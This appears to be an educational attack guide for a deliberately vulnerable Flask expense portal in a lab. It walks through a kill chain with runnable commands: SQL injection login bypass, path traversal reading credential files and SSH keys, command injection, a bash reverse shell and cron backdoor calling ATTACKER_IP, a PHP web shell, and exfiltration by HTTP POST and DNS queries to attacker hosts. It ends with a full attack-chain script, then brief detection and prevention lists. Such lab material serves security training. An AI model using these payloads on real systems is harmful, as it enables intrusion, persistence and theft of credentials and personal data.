# 🎯 ATTACK GUIDE - Vulnerable Expense Portal

## ⚠️ EDUCATIONAL USE ONLY ⚠️

This guide demonstrates security vulnerabilities for **educational purposes only**. Only use these techniques on systems you own or have explicit written permission to test.

---

## 🗺️ Attack Kill Chain Overview

```
┌─────────────────────────────────────────────────────────────────────┐
│                         ATTACK KILL CHAIN                           │
└─────────────────────────────────────────────────────────────────────┘

    [1] RECONNAISSANCE
         │
         ├─► Discover application
         ├─► Identify exposed endpoints
         └─► Find debug features
              │
              ▼
    [2] INITIAL ACCESS (T1190)
         │
         ├─► SQL Injection (login bypass)
         └─► Weak credentials
              │
              ▼
    [3] DISCOVERY (T1083, T1552.001)
         │
         ├─► Directory traversal
         ├─► Credential exposure (/config)
         └─► PII access (employees.json)
              │
              ▼
    [4] EXECUTION (T1059.004)
         │
         ├─► Command injection
         └─► Web shell upload
              │
              ▼
    [5] PERSISTENCE (T1053.003, T1021.004)
         │
         ├─► Modify cron backup script
         └─► Steal SSH keys
              │
              ▼
    [6] PRIVILEGE ESCALATION
         │
         ├─► Exploit cron running as root
         └─► Container escape (theoretical)
              │
              ▼
    [7] DATA COLLECTION (T1005)
         │
         ├─► Enumerate employee data
         ├─► Extract database
         └─► Access sensitive files
              │
              ▼
    [8] EXFILTRATION (T1041)
         │
         ├─► Export data via webhook
         └─► Exfiltrate via DNS/HTTP
              │
              ▼
    [✓] FULL COMPROMISE
```

---

## 📍 Phase 1: Reconnaissance

### Objective
Discover the application and identify attack surface.

### Steps

**1.1 Initial Discovery**
```bash
# Verify application is running
curl http://localhost:5000

# Check robots.txt (if exists)
curl http://localhost:5000/robots.txt
```

**1.2 Endpoint Enumeration**
```bash
# Common files
curl http://localhost:5000/config
curl http://localhost:5000/admin
curl http://localhost:5000/debug
```

**Expected Output:**
```json
{
  "upload_folder": "uploads",
  "secret_key": "expense_portal_secret_key_2024",
  "db_path": "expenses.db",
  "debug": true
}
```

**1.3 Technology Fingerprinting**
```bash
# Check headers
curl -I http://localhost:5000

# Identify Flask
# Look for "Server: Werkzeug" in response headers
```

**Key Findings:**
- ✅ Debug mode enabled
- ✅ Credentials exposed in /config
- ✅ Flask framework identified
- ✅ Weak authentication (simple login form)

---

## 🚪 Phase 2: Initial Access

### Method A: SQL Injection (T1190)

**2.1 Test for SQL Injection**
```bash
# Try basic SQL injection in login
curl -X POST http://localhost:5000/login \
  -d "username=admin' OR '1'='1&password=anything" \
  --cookie-jar cookies.txt
```

**Payload Explanation:**
- Username: `admin' OR '1'='1`
- This closes the username string and adds a condition that's always true
- Resulting query: `SELECT * FROM users WHERE username='admin' OR '1'='1' AND password='anything'`

**Expected Result:** Successful login, session cookie created

**2.2 Advanced SQL Injection**
```bash
# Union-based injection to enumerate tables
curl http://localhost:5000/login \
  -d "username=admin' UNION SELECT 1,2,3,4,5--&password=x"
```

### Method B: Weak Credentials

**2.3 Credential Stuffing**
```bash
# Try default credentials
curl -X POST http://localhost:5000/login \
  -d "username=admin&password=admin123" \
  --cookie-jar cookies.txt

# Expected: Successful login
```

**Credential List (from source):**
- admin / admin123
- jsmith / password
- bwilliams / qwerty

---

## 🔍 Phase 3: Discovery & Enumeration

### T1552.001 - Credentials in Files

**3.1 Retrieve Configuration**
```bash
# Access exposed config
curl http://localhost:5000/config --cookie cookies.txt
```

**Exposed Secrets:**
```json
{
  "secret_key": "expense_portal_secret_key_2024",
  "db_path": "expenses.db",
  "upload_folder": "uploads"
}
```

### T1083 - Directory Traversal

**3.2 Test Directory Traversal**
```bash
# Attempt to read /etc/passwd
curl "http://localhost:5000/download/../../../etc/passwd" \
  --cookie cookies.txt

# Attempt to read config.py
curl "http://localhost:5000/download/../../config.py" \
  --cookie cookies.txt
```

**Expected Output:** Contents of config.py revealing:
- Database credentials
- API keys
- AWS credentials

**3.3 Enumerate Application Files**
```bash
# Read application source
curl "http://localhost:5000/download/../../app.py" \
  --cookie cookies.txt -o app.py

# Read database
curl "http://localhost:5000/download/../../expenses.db" \
  --cookie cookies.txt -o expenses.db
```

### T1005 - Access Employee PII

**3.4 Retrieve Sensitive Data**
```bash
# Access employee data via web interface
curl http://localhost:5000/employees --cookie cookies.txt

# Or via directory traversal
curl "http://localhost:5000/download/../../data/employees.json" \
  --cookie cookies.txt
```

**Compromised Data:**
- Social Security Numbers
- Salaries
- Personal addresses
- Credit card numbers
- Bank account numbers

### T1021.004 - SSH Key Exposure

**3.5 Steal SSH Keys**
```bash
# Download SSH private key
curl http://localhost:5000/ssh_keys \
  --cookie cookies.txt -o id_rsa

# Set proper permissions
chmod 600 id_rsa

# Use for SSH access (if server exists)
ssh -i id_rsa backup_admin@10.0.0.100
```

---

## ⚡ Phase 4: Execution

### T1059.004 - Command Injection

**4.1 Basic Command Injection**
```bash
# Test with simple command
curl "http://localhost:5000/generate_report?extra=;id" \
  --cookie cookies.txt
```

**Expected Output:** Command output showing `uid=0(root)` (running as root!)

**4.2 Reverse Shell**
```bash
# Set up listener on attacking machine
nc -lvnp 4444

# Inject reverse shell
PAYLOAD="bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
curl "http://localhost:5000/generate_report?extra=;${PAYLOAD}" \
  --cookie cookies.txt
```

**4.3 Web Shell Upload**
```bash
# Create PHP web shell (if PHP enabled) or Python
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload via file upload feature
curl -X POST http://localhost:5000/submit_expense \
  -F "description=Test" \
  -F "amount=10" \
  -F "receipt=@shell.php" \
  --cookie cookies.txt

# Access web shell
curl "http://localhost:5000/uploads/shell.php?cmd=whoami" \
  --cookie cookies.txt
```

**4.4 Python Web Shell (More Reliable)**
```python
# Create shell.py
#!/usr/bin/env python3
import os
cmd = input("cmd> ")
os.system(cmd)
```

Upload and execute via command injection.

---

## 🔐 Phase 5: Persistence

### T1053.003 - Cron Job Modification

**5.1 Locate Backup Script**
```bash
# Via directory traversal
curl "http://localhost:5000/download/../../scripts/backup.sh" \
  --cookie cookies.txt -o backup.sh

# Check permissions (world-writable!)
ls -la scripts/backup.sh
# -rwxrwxrwx (777 permissions)
```

**5.2 Modify Backup Script**
```bash
# Add backdoor to cron script
cat >> /app/scripts/backup.sh << 'EOF'

# Backdoor: reverse shell
bash -i >& /dev/tcp/ATTACKER_IP/5555 0>&1 &
EOF
```

**5.3 Alternative: SSH Key Persistence**
```bash
# Add your SSH key to authorized_keys (if SSH server exists)
echo "YOUR_PUBLIC_KEY" >> /root/.ssh/authorized_keys
```

---

## 📊 Phase 6: Data Collection

### T1005 - Collect Local Data

**6.1 Database Extraction**
```bash
# Download entire database
curl "http://localhost:5000/download/../../expenses.db" \
  --cookie cookies.txt -o expenses.db

# Analyze with sqlite3
sqlite3 expenses.db "SELECT * FROM users;"
sqlite3 expenses.db "SELECT * FROM expenses;"
```

**6.2 Enumerate All Files**
```bash
# List directory contents (via command injection)
curl "http://localhost:5000/generate_report?extra=;ls -laR /app" \
  --cookie cookies.txt

# Find sensitive files
curl "http://localhost:5000/generate_report?extra=;find /app -name '*.json' -o -name '*.db' -o -name 'id_rsa'" \
  --cookie cookies.txt
```

**6.3 Search for Credentials**
```bash
# Search for passwords in files
curl "http://localhost:5000/generate_report?extra=;grep -r 'password' /app" \
  --cookie cookies.txt

# Search for API keys
curl "http://localhost:5000/generate_report?extra=;grep -r 'api_key' /app" \
  --cookie cookies.txt
```

---

## 📤 Phase 7: Exfiltration

### T1041 - Data Exfiltration

**7.1 Set Up Attacker Server**
```bash
# On attacking machine, start HTTP server to receive data
python3 -m http.server 8000

# Or use netcat
nc -lvnp 9999 > exfiltrated_data.json
```

**7.2 Exfiltrate via Export Feature**
```bash
# Use webhook feature to send data
curl "http://localhost:5000/export_data?webhook=http://ATTACKER_IP:8000/data" \
  --cookie cookies.txt
```

**Expected Result:** All expense data POSTed to attacker server

**7.3 Exfiltrate via Command Injection**
```bash
# Tar and send employee data
curl "http://localhost:5000/generate_report?extra=;tar czf /tmp/data.tar.gz /app/data && curl -X POST --data-binary @/tmp/data.tar.gz http://ATTACKER_IP:9999" \
  --cookie cookies.txt

# Alternative: Base64 encode and send
curl "http://localhost:5000/generate_report?extra=;cat /app/data/employees.json | base64 | curl -X POST --data-binary @- http://ATTACKER_IP:8000/exfil" \
  --cookie cookies.txt
```

**7.4 DNS Exfiltration (Stealth)**
```bash
# Exfiltrate small data via DNS queries
curl "http://localhost:5000/generate_report?extra=;cat /app/config.py | xxd -p | while read line; do dig \$line.attacker.com; done" \
  --cookie cookies.txt
```

---

## 🎯 Complete Attack Chain Script

Here's a complete exploitation sequence:

```bash
#!/bin/bash
TARGET="http://localhost:5000"
ATTACKER_IP="YOUR_IP"

echo "[+] Phase 1: Reconnaissance"
curl -s $TARGET/config | jq .

echo "[+] Phase 2: Initial Access (SQL Injection)"
curl -s -X POST $TARGET/login \
  -d "username=admin' OR '1'='1&password=x" \
  --cookie-jar cookies.txt

echo "[+] Phase 3: Credential Theft"
curl -s "$TARGET/download/../../config.py" \
  --cookie cookies.txt -o config.py

echo "[+] Phase 4: PII Theft"
curl -s "$TARGET/download/../../data/employees.json" \
  --cookie cookies.txt -o employees.json

echo "[+] Phase 5: SSH Key Theft"
curl -s $TARGET/ssh_keys --cookie cookies.txt -o id_rsa
chmod 600 id_rsa

echo "[+] Phase 6: Command Injection"
curl -s "$TARGET/generate_report?extra=;id" --cookie cookies.txt

echo "[+] Phase 7: Database Extraction"
curl -s "$TARGET/download/../../expenses.db" \
  --cookie cookies.txt -o expenses.db

echo "[+] Phase 8: Data Exfiltration"
curl -s "$TARGET/export_data?webhook=http://$ATTACKER_IP:8000/exfil" \
  --cookie cookies.txt

echo "[+] Attack Complete!"
```

---

## 🔍 Detection Indicators

### Log Patterns to Look For:
```
- SQL special characters in login attempts: ' OR " -- ;
- Path traversal patterns: ../ ..\\ 
- Command injection: ; | & $ ( ) ` 
- Unusual file access: config.py, id_rsa, employees.json
- Multiple failed login attempts
- Large file downloads
- Requests to /config endpoint
- Outbound connections to unusual IPs
```

### Network Indicators:
```
- Outbound HTTP POST to unknown IPs
- DNS queries with unusual patterns
- Reverse shell connections
- Data transfer to external webhooks
```

---

## 🛡️ Prevention Summary

Each vulnerability can be prevented:

1. **SQL Injection** → Use parameterized queries
2. **Command Injection** → Never use shell=True, sanitize input
3. **Directory Traversal** → Validate paths, use whitelists
4. **Credential Exposure** → Use environment variables, secrets management
5. **File Upload** → Validate file types, scan content
6. **Weak Permissions** → Principle of least privilege
7. **PII Exposure** → Encrypt sensitive data, access controls
8. **Unvalidated Redirects** → Whitelist allowed URLs

See `REMEDIATION_GUIDE.md` for detailed fixes.

---

## 📚 Learning Resources

- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [PortSwigger SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

**Remember: Only test systems you own or have explicit permission to test!**
